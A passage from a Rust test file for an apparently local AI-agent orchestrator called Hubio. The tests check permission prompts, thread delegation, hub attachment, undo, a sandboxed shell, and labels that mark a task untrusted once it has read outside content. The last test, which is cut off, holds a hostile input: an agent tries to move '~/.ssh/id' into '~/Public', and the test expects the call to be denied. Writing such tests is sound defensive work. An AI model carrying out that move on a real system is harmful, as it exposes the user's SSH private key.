        let done = call(&mut core);
        assert_eq!(done["status"], "done", "{done}");
        assert!(
            done["output"]["content"]
                .as_str()
                .unwrap()
                .contains("Par lieu")
        );
        // Une seule réponse par question.
        let again = core.handle_as(&Peer::User, serde_json::from_value(answer(0)).unwrap());
        assert!(!again.ok);
    }

    /// L'orchestrateur liste les agents et lance un thread : une tâche
    /// fille confiée à un autre agent, qui garde ses propres règles.
    #[test]
    fn the_orchestrator_launches_threads() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let parent = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Range mes téléchargements", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let call = |core: &mut Core, op: &str, name: &str, args: Value| {
            run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": parent, "op": op, "name": name, "arguments": args, "reason": "orchestrer"}}),
            )
        };

        let listed = call(&mut core, "1", AGENTS_TOOL, json!({}));
        assert_eq!(listed["status"], "done", "{listed}");
        let agents = listed["output"]["content"].as_str().unwrap();
        assert!(agents.contains("org.hubio.file-sorter"));
        // Ni lui-même, ni un autre orchestrateur.
        assert!(!agents.contains("org.hubio.assistant"));

        let args = json!({"agent": "org.hubio.file-sorter", "description": "Range ~/Downloads"});
        let launched = call(&mut core, "2", DELEGATE_TOOL, args.clone());
        assert_eq!(launched["status"], "done", "{launched}");
        let out: Value =
            serde_json::from_str(launched["output"]["content"].as_str().unwrap()).unwrap();
        let child = out["thread"].as_u64().unwrap();
        let t = core.task(child).unwrap();
        assert_eq!(t.parent, Some(parent));
        assert_eq!(t.agent.as_ref().unwrap().as_str(), "org.hubio.file-sorter");
        // Un thread a les limites d'une réponse (Settings › Limits,
        // décision 31) : l'orchestrateur ne lui donne plus de budget.
        assert_eq!(t.limits, core.limits.reply_budget());
        assert_eq!(t.limits.turns, 30);
        assert_eq!(
            t.limits.actions,
            30 * hubio_protocol::model::ACTIONS_PER_STEP
        );
        // Rejouer le même op ne relance pas de thread.
        call(&mut core, "2", DELEGATE_TOOL, args);
        assert_eq!(core.tasks.len(), 2);

        // Le thread est une tâche ordinaire de l'agent : ses actions
        // passent par sa politique (déplacer = demander).
        let moved = call_tool(&mut core, child, "m", "fs_move", move_a());
        assert_eq!(moved["status"], "pending", "{moved}");

        // Un agent inconnu, ou l'orchestrateur lui-même : refusé.
        let bad = call(
            &mut core,
            "3",
            DELEGATE_TOOL,
            json!({"agent": "org.hubio.assistant", "description": "boucle"}),
        );
        assert_eq!(bad["output"]["is_error"], true, "{bad}");

        // Au rejeu des journaux, le lien parent est retrouvé.
        drop(core);
        let core = open(&f);
        assert_eq!(core.task(child).unwrap().parent, Some(parent));
    }

    /// Aucun agent précis ne convient : Hubio lance l'agent généraliste
    /// (marqué `default`), dans le hub qu'il vient de créer. La note que
    /// l'agent y écrit est rangée dans le hub, et l'écrire ne rend pas la
    /// tâche privée (rien n'a été lu).
    #[test]
    fn hubio_starts_the_general_agent_in_a_hub() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let general = Peer::Agent("org.hubio.general-agent".parse().unwrap());
        let parent = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Un hub pour mes cours de maths avec une fiche sur Riemann", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let call = |core: &mut Core, peer: &Peer, task: u64, op: &str, name: &str, args: Value| {
            run(
                core,
                peer,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "demande"}}),
            )
        };
        let approve = |core: &mut Core, r: &Value| {
            let request = r["request"].as_u64().unwrap();
            run(
                core,
                &Peer::User,
                json!({"method": "resolve", "params": {"request": request, "decision": "once"}}),
            );
        };

        // L'agent généraliste est marqué par défaut, les autres non.
        let listed = call(&mut core, &hubio, parent, "1", AGENTS_TOOL, json!({}));
        let agents: Value =
            serde_json::from_str(listed["output"]["content"].as_str().unwrap()).unwrap();
        let defaults: Vec<&str> = agents
            .as_array()
            .unwrap()
            .iter()
            .filter(|a| a["default"] == true)
            .map(|a| a["agent"].as_str().unwrap())
            .collect();
        assert_eq!(defaults, ["org.hubio.general-agent"]);

        // Le hub, créé avec l'accord de l'utilisateur.
        let create = json!({"name": "Maths courses"});
        let r = call(&mut core, &hubio, parent, "2", "hub_create", create.clone());
        approve(&mut core, &r);
        let r = call(&mut core, &hubio, parent, "2", "hub_create", create);
        assert_eq!(r["status"], "done", "{r}");

        // Un hub inconnu : refusé sans rien lancer.
        let bad = json!({"agent": "org.hubio.general-agent", "description": "x", "hub": "nope"});
        let r = call(&mut core, &hubio, parent, "3", DELEGATE_TOOL, bad);
        assert_eq!(r["status"], "invalid", "{r}");
        assert_eq!(core.tasks.len(), 1);

        // Lancer un thread dans un hub, c'est l'y rattacher : un accord, sauf
        // dans celui que cette tâche vient de créer.
        let other = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Another request", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let args = json!({"agent": "org.hubio.general-agent", "description": "Write a revision sheet on the Riemann hypothesis as a doc", "hub": "maths-courses"});
        let r = call(&mut core, &hubio, other, "4", DELEGATE_TOOL, args.clone());
        assert_eq!(r["status"], "pending", "{r}");
        assert!(r.to_string().contains("hub:maths-courses:attach"), "{r}");
        // Nor when the request is written in that hub's own conversation,
        // unless it read what others wrote or in Strict.
        let here = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "From the hub", "budget": 10, "agent": "org.hubio.assistant", "hub": "maths-courses"}}),
        )["id"]
            .as_u64()
            .unwrap();
        core.policy.safety.profile = crate::safety::Profile::Strict;
        let r = call(&mut core, &hubio, here, "4", DELEGATE_TOOL, args.clone());
        assert_eq!(r["status"], "pending", "{r}");
        core.policy.safety.profile = crate::safety::Profile::Balanced;
        core.tasks.get_mut(&here).unwrap().labels.untrusted = true;
        let r = call(&mut core, &hubio, here, "5", DELEGATE_TOOL, args.clone());
        assert_ne!(r["status"], "done", "{r}");
        core.tasks.get_mut(&here).unwrap().labels.untrusted = false;
        // What the user let the cloud read goes on with the thread, and only
        // that: not a list or a search of its own.
        core.emit(here, "labels_added", json!({"add": {"private": true}}))
            .unwrap();
        core.emit(here, "cloud_consent", json!({"untrusted": false}))
            .unwrap();
        let r = call(&mut core, &hubio, here, "6", DELEGATE_TOOL, args.clone());
        assert_eq!(r["status"], "done", "{r}");
        let out: Value = serde_json::from_str(r["output"]["content"].as_str().unwrap()).unwrap();
        let thread = out["thread"].as_u64().unwrap();
        assert!(core.task(thread).unwrap().labels.private);
        assert_eq!(core.task(thread).unwrap().cloud_consent, None);
        assert!(core.cloud_agreed(thread).is_some());
        core.emit(thread, "labels_added", json!({"add": {"private": true}}))
            .unwrap();
        assert!(core.cloud_agreed(thread).is_none());
        let r = call(&mut core, &hubio, parent, "4", DELEGATE_TOOL, args);
        assert_eq!(r["status"], "done", "{r}");
        let out: Value = serde_json::from_str(r["output"]["content"].as_str().unwrap()).unwrap();
        let child = out["thread"].as_u64().unwrap();
        assert_eq!(
            core.task(child).unwrap().hub.as_deref(),
            Some("maths-courses")
        );
        // Hubio, lui, reste où il était.
        assert_eq!(core.task(parent).unwrap().hub, None);

        // A file-like name is sent back once, then taken as meant.
        let named = json!({"path": "~/Documents/Docs/My_sheet.md", "content": "# Mine"});
        let r = call(&mut core, &general, child, "n0", "fs_write", named.clone());
        assert_eq!(r["status"], "invalid", "{r}");
        assert!(r.to_string().contains("Docs/My sheet.md"), "{r}");
        core.policy.safety.profile = crate::safety::Profile::Strict;
        let r = call(&mut core, &general, child, "n1", "fs_write", named);
        assert_eq!(r["status"], "pending", "{r}");
        let request = r["request"].as_u64().unwrap();
        run(
            &mut core,
            &Peer::User,
            json!({"method": "resolve", "params": {"request": request, "decision": "deny"}}),
        );

        // A new doc is written without asking, unless Settings › Safety says
        // so or the task read what others wrote; it goes in the hub.
        let note = json!({"path": "~/Documents/Docs/Riemann hypothesis.md", "content": "# Riemann hypothesis"});
        core.policy.safety.profile = crate::safety::Profile::Strict;
        let r = call(&mut core, &general, child, "w0", "fs_write", note.clone());
        assert_eq!(r["status"], "pending", "{r}");
        assert!(r.to_string().contains("base.new_docs"), "{r}");
        core.policy.safety.profile = crate::safety::Profile::Balanced;
        core.tasks.get_mut(&child).unwrap().labels.untrusted = true;
        let r = call(&mut core, &general, child, "w1", "fs_write", note.clone());
        assert_eq!(r["status"], "pending", "{r}");
        core.tasks.get_mut(&child).unwrap().labels.untrusted = false;
        let r = call(&mut core, &general, child, "w", "fs_write", note);
        assert_eq!(r["status"], "done", "{r}");
        // It goes on with the doc it made; another thread asks first.
        let more = json!({"path": "~/Documents/Docs/Riemann hypothesis.md", "edits": [{"op": "insert", "at": "end", "markdown": "Zeros."}]});
        let r = call(
            &mut core,
            &general,
            child,
            "w2",
            hubio_tools::doc::EDIT_TOOL,
            more.clone(),
        );
        assert_eq!(r["status"], "done", "{r}");
        let elsewhere = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Edit it", "budget": 10, "agent": "org.hubio.general-agent"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let r = call(
            &mut core,
            &general,
            elsewhere,
            "w3",
            hubio_tools::doc::EDIT_TOOL,
            more,
        );
        assert_eq!(r["status"], "pending", "{r}");
        let made = core.files_made(child);
        assert!(
            made.contains("Riemann hypothesis.md: <Item id=\"x"),
            "{made}"
        );
        assert!(
            f.home
                .join("Documents/Docs/Riemann hypothesis.md")
                .is_file()
        );
        let hub = core.hub("maths-courses").unwrap();
        // Pas une « note de hub » : la note porte l'étiquette du hub, et le
        // hub reçoit la vue Notes qui la montre.
        assert!(
            hub.docs
                .iter()
                .any(|n| n.path == "~/Documents/Docs/Riemann hypothesis.md"),
            "{:?}",
            hub.docs
        );
        assert!(
            hub.members.iter().any(
                |m| m.kind == crate::protocol::MemberKind::App && m.target == "org.hubio.docs"
            )
        );
        // La ranger encore ne change rien : pas de question. Une autre, si.
        let mut again = json!({"hub": "maths-courses", "kind": "doc", "target": "~/Documents/Docs/Riemann hypothesis.md"});
        let r = call(&mut core, &general, child, "a1", "hub_add", again.clone());
        assert_eq!(r["status"], "done", "{r}");
        again["target"] = json!("~/Documents/Docs/Another.md");
        let r = call(&mut core, &general, child, "a2", "hub_add", again);
        assert_eq!(r["status"], "pending", "{r}");
        // A hub the model made up: it is told, the user is not asked.
        let made_up =
            json!({"hub": "trip-to-rome", "kind": "doc", "target": "~/Documents/Docs/Another.md"});
        let r = call(&mut core, &general, child, "a3", "hub_add", made_up);
        assert_eq!(r["status"], "invalid", "{r}");
        assert!(
            r.to_string().contains("works in the hub “maths-courses”"),
            "{r}"
        );
        // Écrire seulement ne rend pas la tâche privée : le nuage reste
        // possible si l'utilisateur le préfère.
        assert!(!core.task(child).unwrap().labels.private);
        // Reading back what it wrote teaches it nothing...
        let own = json!({"path": "~/Documents/Docs/Riemann hypothesis.md"});
        let r = call(&mut core, &general, child, "l0", "doc_read", own.clone());
        assert_eq!(r["status"], "done", "{r}");
        assert!(!core.task(child).unwrap().labels.private);
        // ...until the user writes in it.
        let file = f.home.join("Documents/Docs/Riemann hypothesis.md");
        let was = std::fs::read_to_string(&file).unwrap();
        std::fs::write(&file, format!("{was}\nMy secret.\n")).unwrap();
        let r = call(&mut core, &general, child, "l1", "doc_read", own);
        assert_eq!(r["status"], "done", "{r}");
        assert!(core.task(child).unwrap().labels.private);
        core.tasks.get_mut(&child).unwrap().labels.private = false;
        // Lire, oui.
        let r = call(
            &mut core,
            &general,
            child,
            "l",
            "fs_list",
            json!({"dir": "~/Documents/Docs"}),
        );
        assert_eq!(r["status"], "done", "{r}");
        assert!(core.task(child).unwrap().labels.private);

        // Modifier la note par blocs (décision 49) : lire, puis écrire avec
        // l'accord, comme fs_write.
        let path = "~/Documents/Docs/Riemann hypothesis.md";
        let r = call(
            &mut core,
            &general,
            child,
            "dr",
            "doc_read",
            json!({"path": path}),
        );
        assert_eq!(r["status"], "done", "{r}");
        let read: Value = serde_json::from_str(r["output"]["content"].as_str().unwrap()).unwrap();
        let title = read["content"]
            .as_str()
            .unwrap()
            .lines()
            .next()
            .unwrap()
            .to_owned();
        let id = title
            .trim_start_matches("<!-- ")
            .trim_end_matches(" -->")
            .to_owned();
        // What can't be done is not asked for.
        let wrong = json!({"path": path, "edits": [{"op": "replace", "id": "b000000", "markdown": "Ones."}]});
        let r = call(&mut core, &general, child, "dw", "doc_edit", wrong);
        assert_eq!(r["status"], "invalid", "{r}");
        let edit = json!({"path": path, "edits": [{"op": "insert", "after": id, "markdown": "## Statement"}]});
        let r = call(&mut core, &general, child, "de", "doc_edit", edit.clone());
        assert_eq!(r["status"], "pending", "{r}");
        approve(&mut core, &r);
        let r = call(&mut core, &general, child, "de", "doc_edit", edit);
        assert_eq!(r["status"], "done", "{r}");
        let on_disk =
            std::fs::read_to_string(f.home.join("Documents/Docs/Riemann hypothesis.md")).unwrap();
        assert_eq!(
            on_disk,
            "# Riemann hypothesis\n\n## Statement\n\nZeros.\n\nMy secret.\n"
        );
        // Le changement se défait comme les autres.
        let changes = core.changes_of(child, false);
        assert!(
            changes
                .iter()
                .any(|c| matches!(c.undo, Some(hubio_tools::UndoEntry::Revert { .. })))
        );

        // Annuler la tâche retire la note, et du disque et du hub.
        for method in ["pause_task", "undo_task"] {
            run(
                &mut core,
                &Peer::User,
                json!({"method": method, "params": {"task": child}}),
            );
        }
        assert!(!f.home.join("Documents/Docs/Riemann hypothesis.md").exists());
        assert!(core.hub("maths-courses").unwrap().docs.is_empty());

        // A thread started outside the hub, put in it afterwards: what it
        // made goes with it, in the same approval.
        let args = json!({"agent": "org.hubio.general-agent", "description": "Explain Gauss"});
        let r = call(&mut core, &hubio, parent, "5", DELEGATE_TOOL, args);
        let out: Value = serde_json::from_str(r["output"]["content"].as_str().unwrap()).unwrap();
        let late = out["thread"].as_u64().unwrap();
        let gauss = json!({"path": "~/Documents/Docs/Gauss.md", "content": "# Gauss"});
        let r = call(&mut core, &general, late, "w", "fs_write", gauss);
        assert_eq!(r["status"], "done", "{r}");
        // Not a file the user threw away since.
        let gone = json!({"path": "~/Documents/Docs/Euler.md", "content": "# Euler"});
        let r = call(&mut core, &general, late, "x", "fs_write", gone);
        assert_eq!(r["status"], "done", "{r}");
        std::fs::remove_file(f.home.join("Documents/Docs/Euler.md")).unwrap();
        assert_eq!(core.files_written(late), ["~/Documents/Docs/Gauss.md"]);
        assert!(core.hub("maths-courses").unwrap().docs.is_empty());
        let attach = json!({"hub": "maths-courses", "task": late});
        let r = call(
            &mut core,
            &hubio,
            parent,
            "6",
            "hub_attach_task",
            attach.clone(),
        );
        if r["status"] == "pending" {
            approve(&mut core, &r);
            let r = call(&mut core, &hubio, parent, "6", "hub_attach_task", attach);
            assert_eq!(r["status"], "done", "{r}");
        }
        let docs = &core.hub("maths-courses").unwrap().docs;
        assert_eq!(docs.len(), 1, "{docs:?}");
        assert_eq!(docs[0].path, "~/Documents/Docs/Gauss.md");
    }

    /// Hubio crée, modifie et supprime un agent : chaque fois l'accord de
    /// l'utilisateur, puis les mêmes contrôles que depuis l'interface.
    #[test]
    fn hubio_manages_agents_with_approval() {
        let f = fixture();
        let mut core = open(&f);
        let agents = f.home.parent().unwrap().join("agents");
        core.load_user_agents(&agents).unwrap();
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let task = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Fais un agent qui raconte des blagues", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let call = |core: &mut Core, op: &str, name: &str, args: Value| {
            run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "demande de l'utilisateur"}}),
            )
        };
        let approve = |core: &mut Core, r: &Value| {
            let request = r["request"].as_u64().unwrap();
            run(
                core,
                &Peer::User,
                json!({"method": "resolve", "params": {"request": request, "decision": "once"}}),
            );
        };
        let create = json!({"name": "Conteur de blagues", "instructions": "Raconte une blague courte.", "provides": ["task:tell-jokes"]});

        // Demander, puis approuver : l'agent existe, avec un modèle.
        let first = call(&mut core, "1", CREATE_TOOL, create.clone());
        assert_eq!(first["status"], "pending", "{first}");
        assert!(!agents.join("user.conteur-de-blagues").exists());
        approve(&mut core, &first);
        let done = call(&mut core, "1", CREATE_TOOL, create);
        assert_eq!(done["status"], "done", "{done}");
        let out: Value = serde_json::from_str(done["output"]["content"].as_str().unwrap()).unwrap();
        assert_eq!(out["agent"], "user.conteur-de-blagues");
        assert!(
            out["capabilities"]
                .to_string()
                .contains("model:local:invoke")
        );
        assert!(agents.join("user.conteur-de-blagues/AGENTS.md").is_file());
        // Hubio peut aussitôt lui confier un thread.
        let listed = call(&mut core, "2", AGENTS_TOOL, json!({}));
        assert!(
            listed["output"]["content"]
                .as_str()
                .unwrap()
                .contains("user.conteur-de-blagues")
        );

        // Modifier : seulement les instructions.
        let up = json!({"agent": "user.conteur-de-blagues", "instructions": "Deux blagues."});
        let r = call(&mut core, "3", UPDATE_TOOL, up.clone());
        assert_eq!(r["status"], "pending", "{r}");
        approve(&mut core, &r);
        let r = call(&mut core, "3", UPDATE_TOOL, up);
        assert_eq!(r["status"], "done", "{r}");
        let d = run(
            &mut core,
            &Peer::User,
            json!({"method": "get_component", "params": {"id": "user.conteur-de-blagues"}}),
        );
        assert_eq!(d["instructions"], "Deux blagues.");
        assert_eq!(d["manifest"]["provides"], json!(["task:tell-jokes"]));

        // Un agent du système : demandé, approuvé, mais refusé par le cœur.
        let sys = json!({"agent": "org.hubio.file-sorter"});
        let r = call(&mut core, "4", DELETE_TOOL, sys.clone());
        approve(&mut core, &r);
        let r = call(&mut core, "4", DELETE_TOOL, sys);
        assert_eq!(r["output"]["is_error"], true, "{r}");
        assert!(r["output"]["content"].as_str().unwrap().contains("system"));

        // Supprimer, après accord.
        let del = json!({"agent": "user.conteur-de-blagues"});
        let r = call(&mut core, "5", DELETE_TOOL, del.clone());
        assert_eq!(r["status"], "pending", "{r}");
        approve(&mut core, &r);
        let r = call(&mut core, "5", DELETE_TOOL, del);
        assert_eq!(r["status"], "done", "{r}");
        assert!(!agents.join("user.conteur-de-blagues").exists());
    }

    /// Un agent qui n'est pas orchestrateur ne voit pas ces outils.
    #[test]
    fn only_orchestrators_delegate() {
        let f = fixture();
        let mut core = open(&f);
        let task = new_task(&mut core);
        let r = core.handle_as(
            &sorter(),
            serde_json::from_value(json!({"method": "call_tool", "params": {"task": task, "op": "x", "name": DELEGATE_TOOL, "arguments": {"agent": "org.hubio.folder-summarizer", "description": "x"}, "reason": "x"}})).unwrap(),
        );
        assert_eq!(r.result.unwrap()["status"], "invalid");
    }

    /// Le shell isolé : `shell:sandbox:run` passe par la politique (par
    /// défaut « demander »), les fichiers entrent et sortent par le cœur, et
    /// une tâche non fiable garde le shell (bac à sable) mais demande.
    #[test]
    fn the_isolated_shell_is_governed() {
        let f = fixture();
        let ws = f.state.with_file_name("ws");
        let sandbox = hubio_agent_sandbox::Sandbox::new(hubio_agent_sandbox::Backend::Bwrap, &ws);
        let probe = sandbox.run(&hubio_agent_sandbox::Request {
            task: 1,
            command: "true".into(),
            timeout_secs: 10,
        });
        if !matches!(probe, Ok(ref r) if r.exit_code == Some(0)) {
            eprintln!("bwrap indisponible, test sauté : {probe:?}");
            return;
        }
        let components = f.state.with_file_name("components");
        let dir = components.join("org.hubio.analyste");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("AGENTS.md"), "Analyse des fichiers.").unwrap();
        std::fs::write(
            dir.join("hubio.toml"),
            r#"
id = "org.hubio.analyste"
name = "Analyste"
version = "0.1.0"
kind = "agent"
entry = "AGENTS.md"
capabilities = ["fs:~/Downloads:read", "fs:~/Documents:write", "shell:sandbox:run", "model:local:invoke"]

[agent]
tools = ["shell_exec", "shell_import", "shell_export"]
"#,
        )
        .unwrap();
        let mut core = Core::new(Policy::default(), AuditLog::in_memory());
        core.load_components(&components).unwrap();
        core.set_home(&f.home).unwrap();
        core.set_sandbox(hubio_agent_sandbox::Executor::Local(sandbox), &ws)
            .unwrap();
        core.open_state(&f.state, DEFAULT_RETENTION).unwrap();
        let agent = Peer::Agent("org.hubio.analyste".parse().unwrap());
        let task = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Analyser", "budget": 20, "agent": "org.hubio.analyste"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let call = |core: &mut Core, op: &str, name: &str, args: Value| {
            run(
                core,
                &agent,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "analyser"}}),
            )
        };
        let approve = |core: &mut Core, pending: &Value| {
            run(
                core,
                &Peer::User,
                json!({"method": "resolve", "params": {"request": pending["request"], "approve": true}}),
            );
        };

        let exec = json!({"command": "echo 42 > total.txt && cat total.txt"});
        let pending = call(&mut core, "1", "shell_exec", exec.clone());
        assert_eq!(pending["status"], "pending", "{pending}");
        assert!(
            pending["reason"]
                .as_str()
                .unwrap()
                .contains("shell:sandbox:run")
        );
        approve(&mut core, &pending);
        let done = call(&mut core, "1", "shell_exec", exec);
        let out: Value = serde_json::from_str(done["output"]["content"].as_str().unwrap()).unwrap();
        assert_eq!(out["stdout"], "42\n", "{done}");

        // Importer depuis ~/Downloads : la tâche devient non fiable.
        let import = json!({"from": "~/Downloads/a.pdf"});
        let pending = call(&mut core, "2", "shell_import", import.clone());
        approve(&mut core, &pending);
        let done = call(&mut core, "2", "shell_import", import);
        assert_eq!(done["output"]["labels"]["untrusted"], true, "{done}");

        // Le shell reste possible (rien ne sort du bac à sable), mais demande.
        let pending = call(&mut core, "3", "shell_exec", json!({"command": "ls"}));
        assert_eq!(pending["status"], "pending", "{pending}");

        // Sortir un résultat : une écriture dans ~, annulable.
        let export = json!({"from": "total.txt", "to": "~/Documents/total.txt"});
        let pending = call(&mut core, "4", "shell_export", export.clone());
        assert_eq!(pending["status"], "pending");
        approve(&mut core, &pending);
        let done = call(&mut core, "4", "shell_export", export);
        assert_eq!(done["output"]["is_error"], false, "{done}");
        assert_eq!(
            std::fs::read_to_string(f.home.join("Documents/total.txt")).unwrap(),
            "42\n"
        );
        run(
            &mut core,
            &Peer::User,
            json!({"method": "pause_task", "params": {"task": task}}),
        );
        run(
            &mut core,
            &Peer::User,
            json!({"method": "undo_task", "params": {"task": task}}),
        );
        assert!(!f.home.join("Documents/total.txt").exists());
    }

    #[test]
    fn the_core_moves_the_file_once_with_approval() {
        let f = fixture();
        let mut core = open(&f);
        let task = new_task(&mut core);

        let tools = run(
            &mut core,
            &sorter(),
            json!({"method": "list_tools", "params": {"task": task}}),
        );
        let names: Vec<_> = tools
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["name"].as_str().unwrap())
            .collect();
        assert!(names.contains(&"fs_list") && names.contains(&"fs_move"));

        // Lister : autorisé par défaut, exécuté par le cœur.
        let listed = call_tool(
            &mut core,
            task,
            "1.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        assert_eq!(listed["status"], "done");
        let content: Value =
            serde_json::from_str(listed["output"]["content"].as_str().unwrap()).unwrap();
        assert_eq!(content["entries"].as_array().unwrap().len(), 2);

        // Déplacer : il faut l'utilisateur. Rappeler ne crée pas de 2e demande.
        let pending = call_tool(&mut core, task, "1.move.a", "fs_move", move_a());
        assert_eq!(pending["status"], "pending");
        let again = call_tool(&mut core, task, "1.move.a", "fs_move", move_a());
        assert_eq!(again["request"], pending["request"]);
        let listed_pending = run(&mut core, &Peer::User, json!({"method": "list_pending"}));
        assert_eq!(listed_pending[0]["tool"], "fs_move");
        assert_eq!(
            listed_pending[0]["capabilities"].as_array().unwrap().len(),
            2
        );
        assert!(f.home.join("Downloads/a.pdf").is_file());

        run(
            &mut core,
            &Peer::User,
            json!({"method": "resolve", "params": {"request": pending["request"], "approve": true}}),
        );
        let done = call_tool(&mut core, task, "1.move.a", "fs_move", move_a());
        assert_eq!(done["status"], "done");
        assert_eq!(done["output"]["is_error"], false);
        assert!(f.home.join("Documents/PDF/a.pdf").is_file());

        // Rejouer, même après un redémarrage du cœur : pas de 2e déplacement.
        std::fs::write(f.home.join("Downloads/a.pdf"), "nouveau").unwrap();
        drop(core);
        let mut core = open(&f);
        let replay = call_tool(&mut core, task, "1.move.a", "fs_move", move_a());
        assert_eq!(replay, done);
        assert!(f.home.join("Downloads/a.pdf").is_file());
        assert!(!f.home.join("Documents/PDF/a (1).pdf").exists());

        let t = &run(&mut core, &Peer::User, json!({"method": "list_tasks"}))[0];
        assert_eq!(t["spent"]["actions"], 2);
        assert_eq!(t["reserved"]["actions"], 0);
        assert_eq!(t["tools"].as_array().unwrap().len(), names.len());

        // Le journal garde une entrée d'annulation pour l'écriture.
        let events = run(
            &mut core,
            &Peer::User,
            json!({"method": "task_events", "params": {"task": task}}),
        );
        let returned: Vec<_> = events
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| e["kind"] == "tool_returned")
            .collect();
        assert_eq!(returned[1]["body"]["undo"]["op"], "move_back");
    }

    /// Les outils d'un composant WASM (org.hubio.text-tools) passent par le
    /// même courtier que ceux du système : visibles selon les capabilities
    /// de l'agent, évalués par la politique, journalisés, annulables.
    #[test]
    fn wasm_tools_are_governed_like_the_others() {
        let f = fixture();
        std::fs::create_dir_all(f.home.join("Documents/Docs")).unwrap();
        std::fs::write(f.home.join("Documents/rapport.md"), "# Rapport\n## Suite\n").unwrap();
        let mut core = open(&f);
        core.register(
            Manifest::from_toml(
                r#"
                id = "org.example.writer"
                name = "Rédacteur"
                version = "0.1.0"
                kind = "agent"
                entry = "AGENTS.md"
                capabilities = ["tool:*:invoke", "fs:~/Documents:read", "fs:~/Documents/Docs:write", "fs:~/Downloads:read"]
                [agent]
                tools = ["text_stats", "markdown_outline", "text_slug", "fs_read"]
                "#,
            )
            .unwrap(),
        );
        let writer = Peer::Agent("org.example.writer".parse().unwrap());
        let task = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Plan", "budget": 20, "agent": "org.example.writer"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let call = |core: &mut Core, op: &str, name: &str, args: Value| {
            run(
                core,
                &writer,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "plan"}}),
            )
        };

        let tools = run(
            &mut core,
            &writer,
            json!({"method": "list_tools", "params": {"task": task}}),
        );
        let names: Vec<_> = tools
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["name"].as_str().unwrap())
            .collect();
        assert_eq!(
            names,
            [
                "ask_user",
                "changes_list",
                "changes_undo",
                "fs_read",
                "markdown_outline",
                "text_slug",
                "text_stats",
                "todo_write"
            ]
        );

        // Lire : autorisé par défaut (invoke et fs:read).
        let stats = call(
            &mut core,
            "1",
            "text_stats",
            json!({"path": "~/Documents/rapport.md"}),
        );
        assert_eq!(stats["status"], "done", "{stats}");
        assert!(
            stats["output"]["content"]
                .as_str()
                .unwrap()
                .starts_with("2 lines")
        );

        // Hors du manifeste du composant : refusé avant d'exécuter.
        let out = call(
            &mut core,
            "2",
            "text_stats",
            json!({"path": "~/Downloads/a.pdf"}),
        );
        assert_eq!(out["status"], "invalid", "{out}");

        // Écrire : il faut l'utilisateur, puis le fichier est créé une fois.
        let args = json!({"path": "~/Documents/rapport.md", "to": "~/Documents/Docs/plan.md"});
        let pending = call(&mut core, "3", "markdown_outline", args.clone());
        assert_eq!(pending["status"], "pending", "{pending}");
        let listed = run(&mut core, &Peer::User, json!({"method": "list_pending"}));
        let caps: Vec<_> = listed[0]["capabilities"]
            .as_array()
            .unwrap()
            .iter()
            .map(|c| c.as_str().unwrap())
            .collect();
        assert_eq!(
            caps,
            [
                "tool:org.hubio.text-tools/markdown_outline:invoke",
                "fs:~/Documents/rapport.md:read",
                "fs:~/Documents/Docs/plan.md:write"
            ]
        );
        assert!(!f.home.join("Documents/Docs/plan.md").exists());
        run(
            &mut core,
            &Peer::User,
            json!({"method": "resolve", "params": {"request": pending["request"], "approve": true}}),
        );
        let done = call(&mut core, "3", "markdown_outline", args);
        assert_eq!(done["status"], "done", "{done}");
        assert_eq!(
            std::fs::read_to_string(f.home.join("Documents/Docs/plan.md")).unwrap(),
            "- Rapport\n  - Suite\n"
        );
        let events = run(
            &mut core,
            &Peer::User,
            json!({"method": "task_events", "params": {"task": task}}),
        );
        let undo = events
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| e["kind"] == "tool_returned")
            .find_map(|e| e["body"].get("undo"))
            .unwrap()
            .clone();
        assert_eq!(
            undo,
            json!({"op": "remove", "path": "~/Documents/Docs/plan.md"})
        );

        // Le file-sorter ne déclare pas tool:…:invoke : il ne voit rien.
        let sorter_task = new_task(&mut core);
        let tools = run(
            &mut core,
            &sorter(),
            json!({"method": "list_tools", "params": {"task": sorter_task}}),
        );
        assert!(
            !tools
                .as_array()
                .unwrap()
                .iter()
                .any(|t| t["name"].as_str().unwrap().starts_with("text_"))
        );
    }

    #[test]
    fn refusals_and_invalid_calls() {
        let f = fixture();
        let mut core = open(&f);
        let task = new_task(&mut core);
        // Hors manifeste : refusé, enregistré.
        let ssh = call_tool(
            &mut core,
            task,
            "1.ssh",
            "fs_move",
            json!({"from": "~/.ssh/id", "to_dir": "~/Public"}),
        );
        assert_eq!(ssh["status"], "denied");
        assert!(ssh["request"].as_u64().unwrap() > 0);
